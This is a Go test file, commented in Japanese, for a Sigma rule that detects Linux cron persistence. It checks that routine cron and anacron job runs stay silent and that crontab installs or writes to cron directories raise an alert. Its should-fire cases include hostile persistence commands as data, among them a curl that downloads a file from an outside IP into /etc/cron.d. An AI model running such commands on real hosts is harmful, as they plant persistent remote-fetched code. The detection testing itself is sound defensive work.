package detection

import (
	"strings"
	"testing"
)

// Linux Cron Persistence は、cron / anacron が置き場所の仕事を**実行**するだけで鳴っていた
// （2026-10-23、Linux 2 台が毎時・24 時間で 50 件）。書き込み・登録は鳴り続け、実行だけを外す。
//
// **イベントは検証EC2 の events.raw_data をそのまま写している。** 初版（#1613）の試験は
// parent_name に親のフルパスを入れていたので、実物（parent_name は "cron" という名前）で
// 起きる ParentImage の取り違えを試験が隠し、反映後も毎時鳴り続けた。
func TestRulepackCronPersistenceIgnoresCronRunningItsJobs(t *testing.T) {
	t.Skip("公開版は rulepacks/core.json を同梱しない（読むルールが無い）")
	const ruleName = "Linux Cron Persistence (crontab install/edit)"
	ev := NewSigmaEvaluator()
	if err := ev.LoadRule(rulepackRuleContent(t, ruleName)); err != nil {
		t.Fatalf("%s の読み込みに失敗: %v", ruleName, err)
	}
	if ev.RuleCount() != 1 {
		t.Fatalf("読み込めた規則が %d 件。評価できていない", ev.RuleCount())
	}
	type proc struct {
		image, parentImage, parentName, cmd, ancestry string
	}
	// 別名の当て方に順不同が残っていると、同じイベントで結果が揺れる。
	// 1 回では見逃すので、何度も評価して全部同じ答えであることを求める。
	fires := func(p proc) (fired bool) {
		for i := 0; i < 64; i++ {
			event := map[string]interface{}{
				"type": "process", "image_path": p.image, "command_line": p.cmd,
				"parent_image": p.parentImage, "parent_name": p.parentName,
			}
			if p.ancestry != "" {
				event["ancestry"] = p.ancestry
				var imgs []interface{}
				for _, s := range strings.Fields(p.ancestry) {
					imgs = append(imgs, s)
				}
				event["ancestor_images"] = imgs
			}
			addPipelineSigmaAliases(event)
			got := len(ev.EvaluateEvent(event)) > 0
			if i > 0 && got != fired {
				t.Fatalf("同じイベントで答えが揺れた（%d 回目）: %q", i, p.cmd)
			}
			fired = got
		}
		return fired
	}

	// 鳴ってはいけない: cron / anacron が仕事を走らせる（実測の形そのもの）。
	for _, p := range []proc{
		// Debian / Ubuntu
		{"/bin/sh", "/usr/sbin/cron", "cron", "/bin/sh -c    cd / && run-parts --report /etc/cron.hourly", "/usr/sbin/cron /usr/sbin/cron"},
		{"/bin/sh", "/usr/sbin/cron", "cron", "/bin/sh -c test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )", "/usr/sbin/cron /usr/sbin/cron"},
		{"/usr/bin/run-parts", "/bin/sh", "sh", "run-parts --report /etc/cron.hourly", "/bin/sh /usr/sbin/cron /usr/sbin/cron"},
		{"/etc/cron.daily/logrotate", "/usr/bin/run-parts", "run-parts", "/bin/sh /etc/cron.daily/logrotate", "/usr/bin/run-parts /bin/sh /usr/sbin/cron /usr/sbin/cron"},
		{"/etc/cron.daily/apt-compat", "/usr/bin/run-parts", "run-parts", "/bin/sh /etc/cron.daily/apt-compat", "/usr/bin/run-parts /bin/sh /usr/sbin/cron /usr/sbin/cron"},
		// RHEL（run-parts はシェルスクリプトで、補助コマンドの子を作る）
		{"/bin/bash", "/usr/sbin/crond", "crond", "/bin/bash -c run-parts /etc/cron.hourly", "/usr/sbin/crond /usr/sbin/crond"},
		{"/bin/run-parts", "/usr/sbin/crond", "crond", "/usr/bin/bash /bin/run-parts /etc/cron.hourly", "/usr/sbin/crond /usr/sbin/crond"},
		{"/bin/basename", "/bin/bash", "bash", "basename /etc/cron.hourly/0anacron", "/bin/bash /usr/sbin/crond /usr/sbin/crond"},
		{"/bin/logger", "/bin/bash", "bash", "logger -p cron.notice -t run-parts[435942] (/etc/cron.hourly) starting 0anacron", "/bin/bash /usr/sbin/crond /usr/sbin/crond"},
		{"/bin/sed", "/bin/bash", "bash", "sed 1i\\\n/etc/cron.hourly/0anacron:\\\n", "/bin/bash /usr/sbin/crond /usr/sbin/crond"},
		{"/etc/cron.hourly/0anacron", "/bin/bash", "bash", "/usr/bin/sh /etc/cron.hourly/0anacron", "/bin/bash /usr/sbin/crond /usr/sbin/crond"},
		{"/bin/sh", "/usr/sbin/anacron", "anacron", "/bin/sh -c nice run-parts /etc/cron.daily", "/usr/sbin/anacron"},
		// 系統を引けなかった（プロセスが先に終わった）補助コマンド
		{"/bin/basename", "/bin/bash", "bash", "basename /etc/cron.hourly/0anacron", "/bin/bash"},
		{"/bin/logger", "/bin/bash", "bash", "logger -p cron.notice -t run-parts[1] (/etc/cron.hourly) finished 0anacron", "/bin/bash"},
	} {
		if fires(p) {
			t.Errorf("cron の仕事の実行で鳴っている（毎時の誤検知が戻る）: %q", p.cmd)
		}
	}

	// 鳴るべき: 登録・編集・置き場所への書き込み。
	for _, p := range []proc{
		{"/bin/sh", "/bin/bash", "bash", `/bin/sh -c (crontab -l; echo "* * * * * /tmp/x") | crontab -`, "/bin/bash /usr/sbin/sshd"},
		{"/usr/bin/crontab", "/bin/bash", "bash", "crontab -e", "/bin/bash /usr/sbin/sshd"},
		{"/bin/cp", "/bin/bash", "bash", "cp /tmp/evil /etc/cron.d/evil", "/bin/bash /usr/sbin/sshd"},
		// run-parts を書き足しても、cron の系統でなければ抜けられない。
		{"/bin/sh", "/bin/bash", "bash", "/bin/sh -c cp /tmp/evil /etc/cron.hourly/evil && run-parts /etc/cron.hourly", "/bin/bash /usr/sbin/sshd"},
		// cron の系統の中でも、置き場所へ書き込めば鳴る（cron の仕事を使った再設置）。
		{"/bin/sh", "/usr/sbin/cron", "cron", "/bin/sh -c echo '* * * * * root /tmp/x' > /etc/cron.d/x", "/usr/sbin/cron /usr/sbin/cron"},
		{"/bin/cp", "/bin/sh", "sh", "cp /tmp/x /etc/cron.hourly/x", "/bin/sh /usr/sbin/crond /usr/sbin/crond"},
		{"/usr/bin/curl", "/bin/sh", "sh", "curl -o /etc/cron.d/x http://203.0.113.9/x", "/bin/sh /usr/sbin/cron /usr/sbin/cron"},
		// 補助コマンドの形を真似ても、書き込めば鳴る。
		{"/bin/sed", "/bin/bash", "bash", "sed -i 1i\\x /etc/cron.d/x", "/bin/bash"},
	} {
		if !fires(p) {
			t.Errorf("鳴るべき実行で鳴らない: %q (ancestry=%s)", p.cmd, p.ancestry)
		}
	}
}

// 同じ Sigma 名に複数の元がある別名は、毎回同じ元が勝つ。ParentImage は
// 名前（parent_name）ではなくフルパス（parent_image）。
func TestPipelineAliasesPreferFullParentPath(t *testing.T) {
	for i := 0; i < 200; i++ {
		event := map[string]interface{}{
			"parent_image": "/usr/sbin/cron", "parent_name": "cron",
			"ancestry": "/usr/sbin/cron /usr/sbin/cron", "ancestor_images": []interface{}{"/usr/sbin/cron"},
		}
		addPipelineSigmaAliases(event)
		if got := event["ParentImage"]; got != "/usr/sbin/cron" {
			t.Fatalf("%d 回目: ParentImage = %v（名前が勝った）", i, got)
		}
		if got := event["AncestorImages"]; got != "/usr/sbin/cron /usr/sbin/cron" {
			t.Fatalf("%d 回目: AncestorImages = %v（配列が勝った）", i, got)
		}
	}
}
